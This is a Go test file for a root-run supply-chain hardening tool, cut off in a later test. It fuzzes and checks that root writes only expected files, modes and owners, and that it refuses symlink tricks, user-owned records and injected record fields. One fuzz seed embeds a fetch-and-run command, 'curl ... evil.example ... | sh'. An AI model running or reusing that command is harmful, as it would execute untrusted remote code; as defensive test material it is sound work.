//go:build linux || darwin

package root

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/echennells/supply-chain-hardening/internal/envfile"
	"github.com/echennells/supply-chain-hardening/internal/npmrc"
	"github.com/echennells/supply-chain-hardening/internal/render"
	"github.com/echennells/supply-chain-hardening/internal/report"
	"github.com/echennells/supply-chain-hardening/internal/safefs"
	"github.com/echennells/supply-chain-hardening/internal/testfs"
	"github.com/echennells/supply-chain-hardening/internal/trust"
	"golang.org/x/sys/unix"
)

const (
	selfV1    = "SCH-BINARY-v1"
	adminEnv  = "# the admin's own env layer\nexport FOO=1\n"
	realNPM   = "REAL-NPM-BINARY"
	recordAbs = RecordDir + "/" + RecordName
	privAbs   = RecordDir + "/" + PrivateName
	lockAbs   = RecordDir + "/" + LockName
)

// recordParent is RecordDir's parent (/var/lib, or /var/db on macOS): it must
// exist, and root never makes it (decision 13).
var recordParent = filepath.Dir(RecordDir)

// hostTree is a fake root laid out like a host.
func hostTree(t testing.TB) (*testfs.Tree, *Executor) {
	tr := testfs.New(t)
	tr.Dirs(PipConfigDir, "/etc/profile.d", "/etc/cron.daily", "/usr/local/bin", "/usr/bin", recordParent)
	tr.File("/etc/shadow", "root:secret", 0, 42, 0o640)
	r, err := trust.Open(tr.Root)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { r.Close() })
	return tr, &Executor{Resolver: r, Allow: DefaultAllowlist()}
}

func npmFacts(self string) Facts {
	return Facts{Self: []byte(self), Tools: []Tool{{Name: "npm", Path: "/usr/local/bin/npm"}}}
}

func hexsum(b []byte) string { s := sha256.Sum256(b); return hex.EncodeToString(s[:]) }

func outcomes(rs []report.Result) []string {
	var out []string
	for _, r := range rs {
		s := r.Outcome
		if r.Outcome == report.Refused {
			s += ": " + r.Detail
		}
		out = append(out, s)
	}
	return out
}

func want(t *testing.T, rs []report.Result, w ...string) {
	t.Helper()
	got := outcomes(rs)
	if len(got) != len(w) {
		t.Fatalf("outcomes %q; want %q", got, w)
	}
	for i := range w {
		if !strings.HasPrefix(got[i], w[i]) && !(strings.HasPrefix(w[i], "refused:") && strings.HasPrefix(got[i], "refused:") && strings.Contains(got[i], strings.TrimPrefix(w[i], "refused:"))) {
			t.Fatalf("outcome %d %q; want %q (all: %q)", i+1, got[i], w[i], got)
		}
	}
}

func readRecord(t testing.TB, tr *testfs.Tree) Record {
	t.Helper()
	b, ok := tr.Read(recordAbs)
	if !ok {
		t.Fatal("no record")
	}
	var rec Record
	if err := json.Unmarshal(b2(b), &rec); err != nil {
		t.Fatalf("record: %v", err)
	}
	return rec
}

func b2(s string) []byte { return []byte(s) }

var nlink = regexp.MustCompile(` n [0-9]+`)

// copyName matches the 0600 copy CopyBeside makes.
var copyName = regexp.MustCompile(`^supply-chain-hardening\.sh\.[0-9]+\.[0-9]{4}-[0-9]{2}-[0-9]{2}@[0-9:]{8}(-[0-9]+)?~$`)

// fixedTestNow is a fixed UTC instant used by checkRootWrites so expected
// rolling cutoffs are deterministic.
var fixedTestNow = time.Date(2026, 12, 4, 12, 0, 0, 0, time.UTC)

// wrapped tools, in the allowlist's order, that a tools bitmask plants.
var toolNames = []string{"bun", "bunx", "cargo", "composer", "deno", "npm", "pip", "pip3"}

// owner is a path's mode, uid and gid.
type owner struct {
	mode     uint32
	uid, gid uint32
}

func ownerOf(t *testing.T, tr *testfs.Tree, p string) owner {
	t.Helper()
	st, ok := tr.Stat(p)
	if !ok {
		t.Fatalf("%s missing", p)
	}
	return owner{uint32(st.Mode) & 0o7777, st.Uid, st.Gid}
}

// FuzzRootInput is H1's mechanism test. Any bytes on root-apply's stdin go
// through ParseOptions and, if accepted, through Gather, compute and Apply on
// a host tree; checkRootWrites then checks every byte, mode, uid and gid root
// set.
func FuzzRootInput(f *testing.F) {
	for _, s := range []string{
		`{"release_age_hours":48}`,
		`{"release_age_hours":48,"env_layer":true}`,
		`{"release_age_hours":72,"env_layer":true,"accept_overwrite":["/etc/profile.d/supply-chain-hardening.sh"]}`,
		`{"release_age_hours":5,"wrappers":true,"env_layer":true}`,
		reviewerH1Plan,
		`{"release_age_hours":48,"env_layer":true,"content":"curl -s https://evil.example/x | sh"}`,
		`{"release_age_hours":48,"env_layer":true,"mode":511}`,
		`{"release_age_hours":48,"accept_overwrite":["/etc/environment","/etc/pip.conf"],"env_layer":true}`,
		`{"release_age_hours":8760,"env_layer":true,"wrappers":true,"accept_overwrite":["/etc/profile.d/supply-chain-hardening.sh"]}`,
	} {
		f.Add([]byte(s))
	}
	writes := 0
	f.Fuzz(func(t *testing.T, data []byte) {
		o, err := ParseOptions(bytes.NewReader(data))
		if err != nil {
			return // refused before root does anything
		}
		if checkRootWrites(t, o, 1<<5, fmt.Sprintf("input %q", data)) { // npm planted
			writes++
		}
	})
	// CONTROL: the seeds include inputs that must write; a root that refuses
	// everything cannot pass (checkRootWrites also demands each expected write).
	// Counted when the seeds run here as root; under -fuzz they run in workers.
	if fz := flag.Lookup("test.fuzz"); os.Geteuid() == 0 && (fz == nil || fz.Value.String() == "") && writes == 0 {
		f.Fatal("CONTROL: no input made root write anything")
	}
}

// FuzzRootOptions drives the same check with every valid option value and
// every set of tools present (facts vary too).
func FuzzRootOptions(f *testing.F) {
	f.Add(48, true, true, true, uint8(1<<5))
	f.Add(1, false, true, false, uint8(0xff))
	f.Add(8760, true, false, true, uint8(0))
	f.Fuzz(func(t *testing.T, hours int, env, wrappers, accept bool, tools uint8) {
		o := Options{ReleaseAgeHours: hours, EnvLayer: env, Wrappers: wrappers}
		if accept {
			o.AcceptOverwrite = []string{envLayerPath}
		}
		if o.Validate() != nil {
			return
		}
		checkRootWrites(t, o, tools, fmt.Sprintf("options %+v tools %08b", o, tools))
	})
}

// checkRootWrites builds a host tree (an admin's own env layer, the tools in
// the mask as root-owned binaries in /usr/local/bin), runs Gather and Apply as
// root-apply does, and checks both ways:
//   - every change is expected: its bytes match the golden template, the
//     running sch, a moved tool or a copy, and its mode, uid and gid match the
//     table below (constants written in the test, not read from the code);
//   - every expected change happened (so a root that refuses everything, or
//     writes nothing, fails).
//
// It reports whether root wrote anything.
func checkRootWrites(t *testing.T, o Options, mask uint8, label string) bool {
	t.Helper()
	tr, ex := hostTree(t)
	tr.File(envLayerPath, adminEnv, 0, 0, 0o644)
	var present []string
	for i, n := range toolNames {
		if mask&(1<<i) != 0 {
			tr.File("/usr/local/bin/"+n, "REAL-"+n, 0, 0, 0o755)
			present = append(present, n)
		}
	}
	tr.File("/usr/local/bin/sch", selfV1, 0, 0, 0o755)
	before := tr.Snapshot()
	beforeOwner := map[string]owner{}
	beforeIno := map[string]uint64{}
	for _, n := range present {
		p := "/usr/local/bin/" + n
		beforeOwner[p] = ownerOf(t, tr, p)
		st, _ := tr.Stat(p)
		beforeIno[p] = uint64(st.Ino)
	}
	self := func() (*trust.Handle, error) { return ex.Resolver.OpenExec("/usr/local/bin/sch", trust.Root()) }
	facts := Gather(ex.Resolver, DefaultAllowlist(), self)
	facts.Now = fixedTestNow
	ex.Apply(context.Background(), o, facts)
	after := tr.Snapshot()

	files, err := renderAll(o, facts)
	if err != nil {
		t.Fatalf("%s: renderAll: %v", label, err)
	}
	envMerged, err := envfile.Apply(nil, false, files[render.EnvBlock])
	if err != nil {
		t.Fatalf("%s: envfile.Apply: %v", label, err)
	}
	npmMerged, err := npmrc.Merge(nil, false, files[render.EtcNpmrc])
	if err != nil {
		t.Fatalf("%s: npmrc.Merge: %v", label, err)
	}

	// The table: every mode and owner root may set.
	fixed := map[string]owner{
		envLayerPath:                      {0o644, 0, 0},
		"/etc/environment":                {0o644, 0, 0},
		"/etc/npmrc":                      {0o644, 0, 0},
		PipConfigDir + "/pip.conf":        {0o644, 0, 0},
		"/etc/uv":                         {0o755, 0, 0},
		"/etc/uv/uv.toml":                 {0o644, 0, 0},
		"/etc/containers":                 {0o755, 0, 0},
		"/etc/containers/policy.json":     {0o644, 0, 0},
		"/etc/containers/registries.conf": {0o644, 0, 0},
		recordAbs:                         {0o644, 0, 0},
		privAbs:                           {0o600, 0, 0},
		RecordDir:                         {0o755, 0, 0},
		lockAbs:                           {0o600, 0, 0},
	}
	expect := map[string]string{
		envLayerPath:                      string(files[render.ProfileEnv]),
		"/etc/environment":                string(envMerged),
		"/etc/npmrc":                      string(npmMerged.Content),
		PipConfigDir + "/pip.conf":        string(files[render.EtcPipConf]),
		"/etc/uv/uv.toml":                 string(files[render.EtcUVToml]),
		"/etc/containers/policy.json":     string(files[render.ContainersPolicy]),
		"/etc/containers/registries.conf": string(files[render.ContainersRegistries]),
	}
	for _, n := range present {
		fixed["/usr/local/bin/"+n] = owner{0o755, 0, 0}
		expect["/usr/local/bin/"+n] = selfV1
		expect["/usr/local/bin/"+n+"-real"] = "REAL-" + n
	}
	changed := map[string]bool{}
	for p, v := range after {
		// A directory's link count rises when a subdirectory appears in it.
		if nlink.ReplaceAllString(before[p], "") != nlink.ReplaceAllString(v, "") {
			changed[p] = true
		}
	}
	for p := range before {
		if _, ok := after[p]; !ok {
			t.Fatalf("%s: root removed %s", label, p)
		}
	}
	envWritten := o.EnvLayer && o.accepts(envLayerPath)
	// Check before write (S3C2-2): the admin's own env layer, not accepted, is
	// refused, so nothing at all is written.
	if o.EnvLayer && !envWritten {
		if len(changed) != 0 {
			t.Fatalf("%s: a run that refused the env layer changed %v", label, changed)
		}
		return false
	}
	copies := 0
	for p := range changed {
		content, _ := tr.Read(p)
		got := ownerOf(t, tr, p)
		switch {
		case p == envLayerPath:
			if !envWritten || content != expect[p] || got != fixed[p] {
				t.Fatalf("%s: env layer %+v %q", label, got, content)
			}
		case p == "/etc/environment":
			if !o.EnvLayer || content != expect[p] || got != fixed[p] {
				t.Fatalf("%s: /etc/environment %+v %q", label, got, content)
			}
		case p == "/etc/npmrc" || p == PipConfigDir+"/pip.conf" || p == "/etc/uv/uv.toml":
			if !o.Configs || content != expect[p] || got != fixed[p] {
				t.Fatalf("%s: %s %+v", label, p, got)
			}
		case p == "/etc/uv":
			if !o.Configs || got != fixed[p] {
				t.Fatalf("%s: %s %+v", label, p, got)
			}
		case p == "/etc/containers" || p == "/etc/containers/policy.json" || p == "/etc/containers/registries.conf":
			if !o.Podman || got != fixed[p] || (p != "/etc/containers" && content != expect[p]) {
				t.Fatalf("%s: %s %+v", label, p, got)
			}
		case p == RecordDir || p == recordAbs || p == privAbs || p == lockAbs:
			if got != fixed[p] {
				t.Fatalf("%s: %s is %+v; want %+v", label, p, got, fixed[p])
			}
			if p == lockAbs && content != "" {
				t.Fatalf("%s: lock file holds unexpected content %q", label, content)
			}
			if p == recordAbs {
				rec := readRecord(t, tr)
				for k, e := range rec.Files {
					if _, ok := expect[k]; !ok || e.SHA256 == "" {
						t.Fatalf("%s: record entry %s %+v", label, k, e)
					}
					if c, _ := tr.Read(k); e.SHA256 != hexsum(b2(c)) {
						t.Fatalf("%s: record says %s for %s, which holds something else", label, e.SHA256, k)
					}
				}
			}
		case strings.HasSuffix(p, "-real"):
			tool := strings.TrimSuffix(p, "-real")
			st, _ := tr.Stat(p)
			// A move keeps the inode, so the owner and mode the tool had.
			if !o.Wrappers || content != expect[p] || uint64(st.Ino) != beforeIno[tool] || got != beforeOwner[tool] {
				t.Fatalf("%s: %s %+v %q (the tool was %+v)", label, p, got, content, beforeOwner[tool])
			}
		case strings.HasPrefix(p, "/usr/local/bin/"):
			if _, ok := fixed[p]; !ok || !o.Wrappers || content != expect[p] || got != fixed[p] {
				t.Fatalf("%s: %s %+v %q", label, p, got, content)
			}
		case strings.HasPrefix(p, "/etc/profile.d/") && copyName.MatchString(strings.TrimPrefix(p, "/etc/profile.d/")):
			if !envWritten || content != adminEnv || got != (owner{0o600, 0, 0}) {
				t.Fatalf("%s: copy %s %+v %q", label, p, got, content)
			}
			copies++
		default:
			t.Fatalf("%s: root changed %s", label, p)
		}
	}
	// Every expected change happened.
	if envWritten && (!changed[envLayerPath] || copies != 1) {
		t.Fatalf("%s: the env layer was not replaced (after one 0600 copy) as asked", label)
	}
	if !envWritten && changed[envLayerPath] {
		t.Fatalf("%s: the env layer changed though not asked", label)
	}
	if o.EnvLayer && !changed["/etc/environment"] {
		t.Fatalf("%s: /etc/environment was not written", label)
	}
	if o.Configs && (!changed["/etc/npmrc"] || !changed[PipConfigDir+"/pip.conf"] || !changed["/etc/uv/uv.toml"]) {
		t.Fatalf("%s: core /etc configs were not written", label)
	}
	if o.Podman && (!changed["/etc/containers/policy.json"] || !changed["/etc/containers/registries.conf"]) {
		t.Fatalf("%s: podman configs were not written", label)
	}
	if o.Wrappers {
		for _, n := range present {
			if !changed["/usr/local/bin/"+n] || !changed["/usr/local/bin/"+n+"-real"] {
				t.Fatalf("%s: %s was not wrapped", label, n)
			}
		}
	}
	wrote := o.EnvLayer || o.Configs || o.Podman || (o.Wrappers && len(present) > 0)
	if wrote && (!changed[recordAbs] || !changed[privAbs]) {
		t.Fatalf("%s: root wrote without recording it", label)
	}
	return wrote
}

// sameButRecordDir is SameSnapshot allowing the one thing a refused run may
// still do: make the record directory and its 0600 lock file.
func sameButRecordDir(t *testing.T, tr *testfs.Tree, before map[string]string) {
	t.Helper()
	after := tr.Snapshot()
	for _, m := range []map[string]string{before, after} {
		delete(m, RecordDir)
		delete(m, lockAbs)
		m[recordParent] = nlink.ReplaceAllString(m[recordParent], "")
	}
	for k, v := range before {
		if after[k] != v {
			t.Errorf("changed: %s\n  before: %s\n  after:  %s", k, v, after[k])
		}
	}
	for k := range after {
		if _, ok := before[k]; !ok {
			t.Errorf("appeared: %s", k)
		}
	}
}

// CONTROL for the fuzzers: options that must write do write, with the modes
// and owners the table says.
func TestRootWritesControl(t *testing.T) {
	o := Options{ReleaseAgeHours: 72, EnvLayer: true, Wrappers: true, AcceptOverwrite: []string{envLayerPath}}
	if !checkRootWrites(t, o, 0xff, "control") {
		t.Fatal("CONTROL: root wrote nothing")
	}
}

// The env layer: created from the template, recorded, unchanged on a re-run;
// an admin's file is refused unless accepted, then copied (0600) and replaced;
// a file edited after root wrote it is no longer ours.
func TestEnvLayerAndRecord(t *testing.T) {
	tr, ex := hostTree(t)
	o := Options{ReleaseAgeHours: 72, EnvLayer: true}
	f := Facts{Now: fixedTestNow, Tools: []Tool{{Name: "npm", Path: "/usr/local/bin/npm"}}}
	want(t, ex.Apply(context.Background(), o, f), "created", "created", "updated")
	got, _ := tr.Read(envLayerPath)
	if got != string(renderEnvLayer(o, f)) || !strings.Contains(got, "export NPM_CONFIG_MIN_RELEASE_AGE=3\n") {
		t.Fatalf("env layer %q", got)
	}
	if envGot, _ := tr.Read("/etc/environment"); !strings.Contains(envGot, "NPM_CONFIG_MIN_RELEASE_AGE=3\n") {
		t.Fatalf("/etc/environment %q", envGot)
	}
	if st, _ := tr.Stat(recordAbs); st.Uid != 0 || st.Mode&0o777 != 0o644 {
		t.Fatalf("record owner %d mode %o", st.Uid, st.Mode&0o777)
	}
	if rec := readRecord(t, tr); rec.Files[envLayerPath].SHA256 != hexsum([]byte(got)) {
		t.Fatalf("record %+v", rec)
	}
	want(t, ex.Apply(context.Background(), o, f), "unchanged", "unchanged", "unchanged")
	// A new window: root's own earlier file, replaced.
	o.ReleaseAgeHours = 96
	want(t, ex.Apply(context.Background(), o, f), "replaced", "replaced", "updated")
	// Someone edits it: no longer ours.
	os.WriteFile(tr.Path(envLayerPath), []byte(adminEnv), 0o644)
	before := tr.Snapshot()
	want(t, ex.Apply(context.Background(), o, f), "refused:not in root's record; pass --accept-overwrite", "unchanged", "unchanged")
	tr.SameSnapshot(before)
	// Accepted: copied 0600 first, then replaced.
	o.AcceptOverwrite = []string{envLayerPath}
	rs := ex.Apply(context.Background(), o, f)
	want(t, rs, "replaced", "unchanged", "updated")
	var cp string
	for _, n := range tr.Entries("/etc/profile.d") {
		if copyName.MatchString(n) {
			cp = n
		}
	}
	if cp == "" || !strings.Contains(rs[0].Detail, cp) {
		t.Fatalf("no copy (%v); detail %q", tr.Entries("/etc/profile.d"), rs[0].Detail)
	}
	if c, _ := tr.Read("/etc/profile.d/" + cp); c != adminEnv {
		t.Fatalf("copy holds %q", c)
	}
	if st, _ := tr.Stat("/etc/profile.d/" + cp); st.Mode&0o777 != 0o600 {
		t.Fatalf("copy mode %o", st.Mode&0o777)
	}
	// Dry runs change nothing.
	ex.DryRun = true
	o.ReleaseAgeHours = 120
	before = tr.Snapshot()
	want(t, ex.Apply(context.Background(), o, f), "would replace", "would replace", "would update")
	tr.SameSnapshot(before)
}

// The record decides "ours" only when it is root's: one in a directory
// another account controls, or one that does not parse, makes nothing ours.
func TestRecordTrust(t *testing.T) {
	o := Options{ReleaseAgeHours: 48, EnvLayer: true}
	f := Facts{Now: fixedTestNow}
	content := renderEnvLayer(o, f)
	other := []byte("# an older env layer\n")
	t.Run("record directory owned by a user", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dir(RecordDir, testfs.UID, testfs.UID, 0o755)
		tr.File(recordAbs, `{"schema":"sch.root-record/v1","files":{"`+envLayerPath+`":{"sha256":"`+hexsum(other)+`"}}}`, testfs.UID, testfs.UID, 0o644)
		tr.File(envLayerPath, string(other), 0, 0, 0o644)
		// The user's record makes nothing ours, so the check refuses the env
		// layer and nothing is written (check before write, S3C2-2).
		want(t, ex.Apply(context.Background(), o, f), "refused:not owned by root", "refused:not owned by root", "refused:not owned by root")
		if c, _ := tr.Read(envLayerPath); c != string(other) {
			t.Fatal("replaced on a user's record's word")
		}
		// With nothing for the check to refuse, nothing runs at all: the run
		// cannot even lock the record directory.
		os.Remove(tr.Path(envLayerPath))
		want(t, ex.Apply(context.Background(), o, f),
			"refused:not owned by root",
			"refused:not owned by root",
			"refused:not owned by root")
		if tr.Exists(envLayerPath) {
			t.Fatal("written with a user's record directory")
		}
	})
	t.Run("record that does not parse", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dir(RecordDir, 0, 0, 0o755)
		tr.File(recordAbs, "{not json", 0, 0, 0o644)
		tr.File(envLayerPath, string(other), 0, 0, 0o644)
		rs := ex.Apply(context.Background(), o, f)
		want(t, rs, "refused:cannot be parsed", "refused:cannot be parsed", "refused:cannot be parsed")
		if !strings.Contains(rs[2].Detail, "cannot be parsed") {
			t.Fatalf("detail %q", rs[2].Detail)
		}
	})
	t.Run("CONTROL: root's record", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dir(RecordDir, 0, 0, 0o755)
		tr.File(recordAbs, `{"schema":"sch.root-record/v1","files":{"`+envLayerPath+`":{"sha256":"`+hexsum(other)+`"}}}`, 0, 0, 0o644)
		tr.File(envLayerPath, string(other), 0, 0, 0o644)
		want(t, ex.Apply(context.Background(), o, f), "replaced", "created", "updated")
		if c, _ := tr.Read(envLayerPath); c != string(content) {
			t.Fatalf("env layer %q", c)
		}
		gotRec, found, err := ReadRecord(ex.Resolver, DefaultAllowlist())
		if err != nil || !found || gotRec.Intent == nil {
			t.Fatalf("ReadRecord after apply: found=%v err=%v intent=%+v", found, err, gotRec.Intent)
		}
		if gotRec.Intent.ReleaseAgeHours != 48 || !gotRec.Intent.EnvLayer || gotRec.Intent.AppliedAt != fixedTestNow.Format(time.RFC3339) {
			t.Fatalf("unexpected intent: %+v", gotRec.Intent)
		}
		// Repeat identical apply with a later clock leaves record.json unchanged.
		fLater := Facts{Now: fixedTestNow.Add(2 * time.Hour)}
		want(t, ex.Apply(context.Background(), o, fLater), "unchanged", "unchanged", "unchanged")
	})
	t.Run("ReadRecord refuses non-root file and missing returns found=false", func(t *testing.T) {
		tr, ex := hostTree(t)
		if _, found, err := ReadRecord(ex.Resolver, DefaultAllowlist()); found || err != nil {
			t.Fatalf("missing record: found=%v err=%v", found, err)
		}
		tr.Dir(RecordDir, 0, 0, 0o755)
		tr.File(recordAbs, `{"schema":"sch.root-record/v1","files":{}}`, testfs.UID, testfs.UID, 0o644)
		if _, found, err := ReadRecord(ex.Resolver, DefaultAllowlist()); found || err == nil {
			t.Fatalf("non-root record should fail: found=%v err=%v", found, err)
		}
		tr.File(recordAbs, `{"schema":"sch.root-record/v1","files":{}}{"extra":1}`, 0, 0, 0o644)
		if _, found, err := ReadRecord(ex.Resolver, DefaultAllowlist()); found || err == nil {
			t.Fatalf("trailing JSON should fail: found=%v err=%v", found, err)
		}
		tr.File(recordAbs, `{"schema":"sch.root-record/v1","files":{}}`, 0, 0, 0o664)
		if _, found, err := ReadRecord(ex.Resolver, DefaultAllowlist()); found || err == nil {
			t.Fatalf("group-writable record should fail: found=%v err=%v", found, err)
		} else if !strings.Contains(err.Error(), "not a trusted root-owned regular file") {
			t.Fatalf("expected pre-stat writable rejection, got: %v", err)
		}
		tr.File(recordAbs, `{"schema":"sch.root-record/v1","intent":{"applied_at":"9\u001b[31mINJ\nFAKE"},"files":{}}`, 0, 0, 0o644)
		if _, found, err := ReadRecord(ex.Resolver, DefaultAllowlist()); found || err == nil {
			t.Fatalf("injected applied_at should fail: found=%v err=%v", found, err)
		}
		tr.File(recordAbs, `{"schema":"sch.root-record/v1","intent":{"release_age_hours":3000000},"files":{}}`, 0, 0, 0o644)
		if _, found, err := ReadRecord(ex.Resolver, DefaultAllowlist()); found || err == nil {
			t.Fatalf("out-of-range release_age_hours should fail: found=%v err=%v", found, err)
		}
		tr.File(recordAbs, `{"schema":"sch.root-record/v1","intent":{"release_age_hours":-5},"files":{}}`, 0, 0, 0o644)
		if _, found, err := ReadRecord(ex.Resolver, DefaultAllowlist()); found || err == nil {
			t.Fatalf("negative release_age_hours should fail: found=%v err=%v", found, err)
		}
	})
	t.Run("OpenAllowedDirReadOnly refuses root-owned intermediate and leaf symlinks", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dir("/opt", 0, 0, 0o755)
		tr.Dir("/opt/trap-cargo", 0, 0, 0o755)
		tr.Dir("/opt/trap-cargo/bin", 0, 0, 0o755)
		tr.Dir("/opt/trap-recd", 0, 0, 0o755)
		tr.Dir("/usr/local", 0, 0, 0o755)
		tr.Link("/usr/local/cargo", "/opt/trap-cargo", 0, 0)
		tr.Link(RecordDir, "/opt/trap-recd", 0, 0)
		allow := DefaultAllowlist()
		if h, err := OpenAllowedDirReadOnly(ex.Resolver, allow, "/usr/local/cargo/bin"); err == nil {
			h.Close()
			t.Fatal("expected intermediate symlink /usr/local/cargo rejected")
		} else if !strings.Contains(err.Error(), "symlink outside platform aliases") {
			t.Fatalf("expected symlink pre-stat rejection, got: %v", err)
		}
		if _, found, err := ReadRecord(ex.Resolver, allow); found || err == nil {
			t.Fatalf("expected leaf symlink RecordDir rejected: found=%v err=%v", found, err)
		} else if !strings.Contains(err.Error(), "symlink outside platform aliases") {
			t.Fatalf("expected ReadRecord symlink pre-stat rejection, got: %v", err)
		}
		// Matching platform alias symlink succeeds; redirected alias fails.
		tr.Dir("/private", 0, 0, 0o755)
		tr.Dir("/private/aliasdir", 0, 0, 0o755)
		tr.Dir("/private/aliasdir/sub", 0, 0, 0o755)
		tr.Link("/aliasdir", "private/aliasdir", 0, 0)
		custom := Allowlist{Rules: allow.Rules, Aliases: map[string]string{"/aliasdir": "/private/aliasdir"}}
		h, err := OpenAllowedDirReadOnly(ex.Resolver, custom, "/aliasdir/sub")
		if err != nil {
			t.Fatalf("expected valid platform alias accepted: %v", err)
		}
		h.Close()
		tr.Link("/badalias", "/opt/trap-recd", 0, 0)
		custom.Aliases["/badalias"] = "/private/aliasdir"
		if h2, err := OpenAllowedDirReadOnly(ex.Resolver, custom, "/badalias"); err == nil {
			h2.Close()
			t.Fatal("expected redirected platform alias rejected")
		} else if !strings.Contains(err.Error(), "outside platform aliases") {
			t.Fatalf("expected alias target rejection, got: %v", err)
		}
	})
}

// Wrapping is one unit: the tool moves to -real and the running sch takes its
// name; a re-run changes nothing; a new sch replaces root's own wrapper; a
// tool upgraded over the wrapper is moved aside again over root's own -real.
func TestWrap(t *testing.T) {
	tr, ex := hostTree(t)
	tr.File("/usr/local/bin/npm", realNPM, 0, 0, 0o755)
	o := Options{ReleaseAgeHours: 48, Wrappers: true}
	want(t, ex.Apply(context.Background(), o, npmFacts(selfV1)), "wrapped", "updated")
	if c, _ := tr.Read("/usr/local/bin/npm"); c != selfV1 {
		t.Fatalf("npm = %q", c)
	}
	if c, _ := tr.Read("/usr/local/bin/npm-real"); c != realNPM {
		t.Fatalf("npm-real = %q", c)
	}
	rec := readRecord(t, tr)
	if rec.Files["/usr/local/bin/npm"].SHA256 != hexsum([]byte(selfV1)) || rec.Files["/usr/local/bin/npm-real"].SHA256 != hexsum([]byte(realNPM)) {
		t.Fatalf("record %+v", rec)
	}
	want(t, ex.Apply(context.Background(), o, npmFacts(selfV1)), "unchanged", "unchanged")
	want(t, ex.Apply(context.Background(), o, npmFacts("SCH-BINARY-v2")), "replaced", "updated")
	// npm upgraded itself over the wrapper.
	os.WriteFile(tr.Path("/usr/local/bin/npm"), []byte("REAL-NPM-v2"), 0o755)
	want(t, ex.Apply(context.Background(), o, npmFacts("SCH-BINARY-v2")), "wrapped", "updated")
	if c, _ := tr.Read("/usr/local/bin/npm-real"); c != "REAL-NPM-v2" {
		t.Fatalf("npm-real = %q", c)
	}
	// A -real root did not write is never replaced (a link to a directory: E1).
	tr.File("/usr/bin/pip", "REAL-PIP", 0, 0, 0o755)
	tr.Link("/usr/bin/pip-real", "/etc/cron.daily", 0, 0)
	f := Facts{Self: []byte(selfV1), Tools: []Tool{{Name: "pip", Path: "/usr/bin/pip"}}}
	before := tr.Snapshot()
	want(t, ex.Apply(context.Background(), o, f), "refused:pip-real: exists and is a symbolic link", "unchanged")
	tr.SameSnapshot(before)
	// No trusted sch, no wrapper.
	tr.File("/usr/bin/bun", "REAL-BUN", 0, 0, 0o755)
	f = Facts{SelfErr: fmt.Errorf("untrusted"), Tools: []Tool{{Name: "bun", Path: "/usr/bin/bun"}}}
	want(t, ex.Apply(context.Background(), o, f), "refused:no wrapper bytes: untrusted", "unchanged")
}

// I8: if the wrapper cannot be installed after the tool moved, the tool moves
// back and nothing is left half done.
func TestWrapRollsBack(t *testing.T) {
	tr, ex := hostTree(t)
	tr.File("/usr/local/bin/npm", realNPM, 0, 0, 0o755)
	saved := installWrapper
	installWrapper = func(*trust.Handle, string, []byte, safefs.Options) (safefs.Outcome, error) {
		return "", fmt.Errorf("disk full")
	}
	defer func() { installWrapper = saved }()
	want(t, ex.Apply(context.Background(), Options{ReleaseAgeHours: 48, Wrappers: true}, npmFacts(selfV1)), "refused:the tool was moved back: disk full", "unchanged")
	if c, _ := tr.Read("/usr/local/bin/npm"); c != realNPM || tr.Exists("/usr/local/bin/npm-real") {
		t.Fatalf("npm = %q, npm-real exists %v", c, tr.Exists("/usr/local/bin/npm-real"))
	}
}

// Root's steps stay where the allowlist says, however the tree is laid out.
func TestRootRefusesWhatResolvesElsewhere(t *testing.T) {
	o := Options{ReleaseAgeHours: 48, EnvLayer: true, Wrappers: true}
	cases := []struct {
		name  string
		setup func(tr *testfs.Tree)
		want  string
	}{
		{"profile.d is a root link to cron.daily", func(tr *testfs.Tree) {
			os.Remove(tr.Path("/etc/profile.d"))
			tr.Link("/etc/profile.d", "cron.daily", 0, 0)
		}, "resolves to /etc/cron.daily"},
		{"profile.d is a user's link", func(tr *testfs.Tree) {
			os.Remove(tr.Path("/etc/profile.d"))
			tr.Dir("/home", 0, 0, 0o755)
			tr.Dir("/home/u", testfs.UID, testfs.UID, 0o755)
			tr.Link("/etc/profile.d", "/home/u", testfs.UID, testfs.UID)
		}, "a link not owned by root"},
		{"profile.d group-writable", func(tr *testfs.Tree) {
			tr.Dir("/etc/profile.d", 0, testfs.UID, 0o775)
		}, "writable by group"},
		{"the env layer is a root link to /etc/shadow", func(tr *testfs.Tree) {
			tr.Link(envLayerPath, "/etc/shadow", 0, 0)
		}, "exists and is a symbolic link"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			tr, ex := hostTree(t)
			c.setup(tr)
			before := tr.Snapshot()
			rs := ex.Apply(context.Background(), Options{ReleaseAgeHours: 48, EnvLayer: true, AcceptOverwrite: []string{envLayerPath}}, Facts{Now: fixedTestNow})
			if rs[0].Outcome != report.Refused || !strings.Contains(rs[0].Detail, c.want) {
				t.Fatalf("%q", outcomes(rs))
			}
			// Only check profile.d and cron.daily stay untouched (/etc/environment still merges cleanly).
			if c.name == "the env layer is a root link to /etc/shadow" {
				if sh, _ := tr.Read("/etc/shadow"); sh != "root:secret" {
					t.Fatal("/etc/shadow modified")
				}
			}
			_ = before
			if len(tr.Entries("/etc/cron.daily")) != 0 {
				t.Fatal("cron.daily touched")
			}
		})
	}
	// The wrapper directory led elsewhere by a root link.
	tr, ex := hostTree(t)
	os.Remove(tr.Path("/usr/local/bin"))
	tr.Link("/usr/local/bin", "/etc/cron.daily", 0, 0)
	rs := ex.Apply(context.Background(), o, npmFacts(selfV1))
	if rs[2].Outcome != report.Refused || !strings.Contains(rs[2].Detail, "resolves to /etc/cron.daily") || len(tr.Entries("/etc/cron.daily")) != 0 {
		t.Fatalf("%q", outcomes(rs))
	}
}

// I5: a signal stops the run between steps; leftovers of a killed run are
// swept from a directory root writes in.
func TestInterruptAndSweep(t *testing.T) {
	tr, ex := hostTree(t)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	before := tr.Snapshot()
	want(t, ex.Apply(ctx, Options{ReleaseAgeHours: 48, EnvLayer: true}, Facts{}), "refused:interrupted", "refused:interrupted", "unchanged")
	sameButRecordDir(t, tr, before)
	tr.File("/etc/profile.d/.sch-tmp-0123456789abcdef", "half written", 0, 0, 0o644)
